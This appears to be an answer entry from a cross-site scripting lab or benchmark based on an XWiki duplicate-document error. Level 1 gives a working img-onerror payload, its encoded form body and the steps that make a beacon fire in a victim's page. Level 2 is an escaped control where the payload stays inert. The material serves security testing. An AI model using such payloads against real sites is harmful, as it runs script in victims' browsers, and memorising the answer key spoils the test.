# document_state_error

### document_state_error-level1

`[GET] /document_state_error/level1/create?name=a`

- payload: `<img src=x onerror="fetch('/beacon/documentstateerrorp1')">`
- body: `name=%3Cimg+src%3Dx+onerror%3D%22fetch%28%27%2Fbeacon%2Fdocumentstateerrorp1%27%29%22%3E&content=x`
- context: state-multi-step duplicate-document error: open `/document_state_error/level1/create?name=%3Cimg%20src%3Dx%20onerror%3D%22fetch%28%27%2Fbeacon%2Fdocumentstateerrorp1%27%29%22%3E`, submit the round-tripped form with non-empty content `x`, then open the same create URL in a victim context; the pre-existing reference is interpolated raw in `.box.errormessage` and the image error fires the beacon.

### document_state_error-level2

`[GET] /document_state_error/level2/create?name=a`

- payload: `no payload — control`
- context: identical query-first save/revisit state machine and duplicate error rendering as level1, but the stored document reference is HTML/XML-escaped before interpolation, matching the upstream XWIKI-20961 patch semantics; the same markup is inert visible text and no execution is the correct result.
